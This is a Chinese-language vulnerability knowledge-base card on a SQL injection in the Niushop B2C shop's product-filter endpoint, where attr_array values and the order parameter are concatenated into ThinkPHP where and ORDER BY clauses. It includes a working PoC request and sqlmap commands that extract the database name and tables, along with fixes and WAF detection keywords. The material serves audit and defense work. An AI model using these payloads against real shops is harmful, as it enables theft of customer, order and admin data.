---
id: web-generic-sqli-niushop-getgoodsbylistconditions-attr-array-where-string
title: Niushop B2C 商品筛选接口 attr_array 二维数组属性值拼接 where 字符串：getGoodsAttributeQuery→BaseModel::getQuery 前台 SQL 注入，sqlmap 直取库表
type: scenario
domain: web
path: web/generic/sqli
technique: niushop-goods-list-by-conditions-attr-array-where-string-injection
tags:
- php
- thinkphp
- sqli
- where-clause
- cms
- ecommerce
- code-audit
- injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1245
  verified_at: '2026-12-14T11:45:59+08:00'
  notes: 已对照原文全文与18张图核对：getGoodsListByConditions 签名（图01）、attr_array 循环拼 (attr_value_id='{$v[2]}' and attr_value_name='{$v[1]}')（图02）、spec_array 分支（图03/04）、getGoodsListNew(page,page_size,condition,order)（图05/09）、getGoodsAttributeQuery→getQuery->where(condition)（图06/07）、viewPageQueryNew ->order(order)（图10/11）、order=7' 报错 near '' LIMIT 24,6'（图12）、attr_array[][2]=8' 报错 near ''8'' and attr_value_name='')'（图13）、sqlmap 识别注入/current-db niushop_b2c/表列表（图14-16）、addslashes 与 order in_array 白名单修复（图17/18）均一致。原文未标注版本区间（仅 Niushop B2C/ThinkPHP 5.0），未设 versions。dedup 首候选为卡自身；promotionZone FIND_IN_SET 与 goodsSearchList ORDER BY 两卡为同产品不同入口/参数/拼接形态，非同一条链，保留三卡；dup-scan 无本卡 pair。无 sources/source_url。未搭建环境复现。
url: /docs/web/generic/sqli/web-generic-sqli-niushop-getgoodsbylistconditions-attr-array-where-string/
draft: false
kb_aliases:
- Niushop attr_array 注入
- getGoodsListByConditions 注入
- Niushop 商品筛选 SQL 注入
- attr_value_id 拼接注入
- ThinkPHP where 字符串条件注入
---

## 一句话结论

Niushop B2C 商城（ThinkPHP 5.0）前台商品筛选接口 `/index.php/wap/goods/getGoodsListByConditions` 把请求二维数组 `attr_array` 的 `$v[2]`（attr_value_id）与 `$v[1]`（attr_value_name）直接拼进字符串条件 `(attr_value_id = '{$v[2]}' and attr_value_name='{$v[1]}')`，经 `getGoodsAttributeQuery` → `NsGoodsAttributeModel::getQuery` → `BaseModel::getQuery` 的 `where($condition)` 当作原始 SQL 片段执行；提交 `attr_array[][2]=8'` 即可触发报错/布尔/时间盲注，sqlmap 直取当前库 `niushop_b2c` 与全部表。同一接口的 `order` 参数也会进入 ORDER BY（属已有排序注入同类，见关联卡）。

## 原理

- **入口**：`Application/(wap/shop)/Controller/Goods.php::getGoodsListByConditions($category_id,$brand_id,$min_price,$max_price,$page,$page_size,$order,$attr_array,$spec_array)`。category/brand/价格分支都用数组条件（安全），但属性筛选走字符串拼接。
- **属性筛选拼接**：`$attr_array` 非空时 `foreach ($attr_array as $k => $v)`，首项 `$attr_str_where = "(attr_value_id = '{$v[2]}' and attr_value_name='{$v[1]}')"`，后续项 `$attr_str_where = $attr_str_where . " or " . "(...)"`；`$v` 直接来自请求的二维数组（如 `attr_array[][2]=...&attr_array[][1]=...`），无过滤。
- **多层透传**：`$attr_query = $goods->getGoodsAttributeQuery($attr_str_where)` → `data/service/Goods.php::getGoodsAttributeQuery($condition)` 中 `new NsGoodsAttributeModel(); $query = $goods_attribute->getQuery($condition, "*", "");` → `data/Model/BaseModel.php::getQuery()` → `$this->field($field)->where($condition)->order($order)->select()`。
- **sink 为什么危险**：ThinkPHP 5 的 `where()` 接收字符串时把它当作**原始 SQL 条件片段**拼进 WHERE，不做转义/参数绑定；`$v[2]` 处的单引号可闭合 `attr_value_id = '...'` 并注入任意条件，`$v[1]` 同理。
- **同接口的 order 注入**：`$order` 原样传给 `$goods->getGoodsListNew($page, $page_size, $condition, $order)` → `data/service/Goods.php::getGoodsListNew` → `BaseModel::viewPageQueryNew` 的 `->order($order)`，属 ORDER BY 拼接注入（与 goodsSearchList 排序注入同一场景类，本卡不重复展开）。
- **修复（文章）**：attr_array 循环内对 `$v[2]`、`$v[1]` 各加 `addslashes`；order 用 `in_array($order, ["goods_id","column1","column2"])` 白名单校验，不在白名单则回退默认值。`addslashes` 只是临时缓解，彻底修复应改为数组条件/参数绑定并对 attr_value_id 整数化。

## 触发条件

- 目标为 Niushop B2C（ThinkPHP 5.0 内核）且 `/index.php/wap/goods/getGoodsListByConditions` 可匿名访问（原文未给版本区间）。
- 请求携带 `attr_array` 二维数组参数进入字符串拼接分支；或 `order` 可控进入排序分支。
- 修复前默认无过滤（文章修复版才加 addslashes/in_array）。
- 数据库为 MySQL（原文 sqlmap 流程 `--dbms "mysql"`）。

## 利用步骤

1. 构造请求：`/index.php/wap/goods/getGoodsListByConditions?category_id=1&brand_id=2&min_price=3&max_price=4&page=5&page_size=6&order=7&attr_array[][2]=8*&spec_array[]=9`（`*` 为 sqlmap 注入标记）。
2. `sqlmap -u "<URL>" --random-agent --batch --dbms "mysql"` 确认注入点（原文识别出布尔/时间盲注与报错）。
3. `sqlmap ... --current-db` 取当前库（原文环境 `niushop_b2c`）。
4. `sqlmap ... -D niushop_b2c --tables` 枚举表，继续 dump 管理员/订单等表。
5. 备选入口：同接口 `order=7'` 也可触发（ORDER BY 处报错 `near ' LIMIT 24,6'`）。

## PoC

```text
GET /index.php/wap/goods/getGoodsListByConditions?category_id=1&brand_id=2&min_price=3&max_price=4&page=5&page_size=6&order=7&attr_array[][2]=8*&spec_array[]=9 HTTP/1.1
Host: target
```

```bash
sqlmap -u "http://target/index.php/wap/goods/getGoodsListByConditions?category_id=1&brand_id=2&min_price=3&max_price=4&page=5&page_size=6&order=7&attr_array[][2]=8*&spec_array[]=9" --random-agent --batch --dbms "mysql" --current-db
sqlmap -u "<同上>" --random-agent --batch --dbms "mysql" -D niushop_b2c --tables
```

原文实测：`attr_array[][2]=8'` 触发 `SQLSTATE[42000] ... near "''8'' and attr_value_name='')' at line 1`；sqlmap 取到库名 `niushop_b2c` 并列出数据表。

## 变体与关联

- [[web-generic-sqli-niushop-promotionzone-group-id-find-in-set-where-string]]：同产品、同为 where 字符串条件 sink，但入口是 `promotionZone`/`group_id` 拼进 `FIND_IN_SET`，最终走 `viewPageQuery`；本卡是 `getGoodsListByConditions`/`attr_array` 二维数组拼 `attr_value_id` 条件，走 `getGoodsAttributeQuery`→`getQuery`，入口参数与 sink 方法均不同。
- [[web-generic-sqli-niushop-goodssearchlist-order-sort-concat]]：同为 Niushop 前台 `order` 参数进 ORDER BY 的排序注入；本接口 `order` 经 `getGoodsListNew`→`viewPageQueryNew` 属同一场景类，故不单独立卡。
- ThinkPHP 5 字符串条件注入通用前提：`where()` 接收用户可控字符串即原始 SQL；审计时搜索 `->where($` 且参数来自请求的调用点。变体：`attr_array[][1]` 同样可注入；若 `attr_value_id` 被整数化，可转向 `attr_value_name` 或 order 分支。

## 检测与防御

- 防御：`where()` 只接受数组条件/参数绑定，禁止把请求参数拼进字符串条件；attr_array 的 `attr_value_id` 整数化、`attr_value_name` 参数绑定（文章 `addslashes` 仅为临时缓解）；order 用白名单映射（文章 `in_array` 修复），绝不复用原始字符串。
- 检测：WAF/日志匹配 `attr_array` 等嵌套数组参数中的单引号、括号、`or `、`sleep(`、`updatexml`、`extractvalue` 特征；`order` 参数出现引号/注释/逗号；sqlmap 对 `getGoodsListByConditions` 的高频请求。
- 代码审计：从 `request()->param()` 的二维数组参数追踪到 `getGoodsAttributeQuery`/`getQuery`/`where($condition)` 的字符串拼接数据流，重点看 service/model 多层透传是否遗漏过滤。
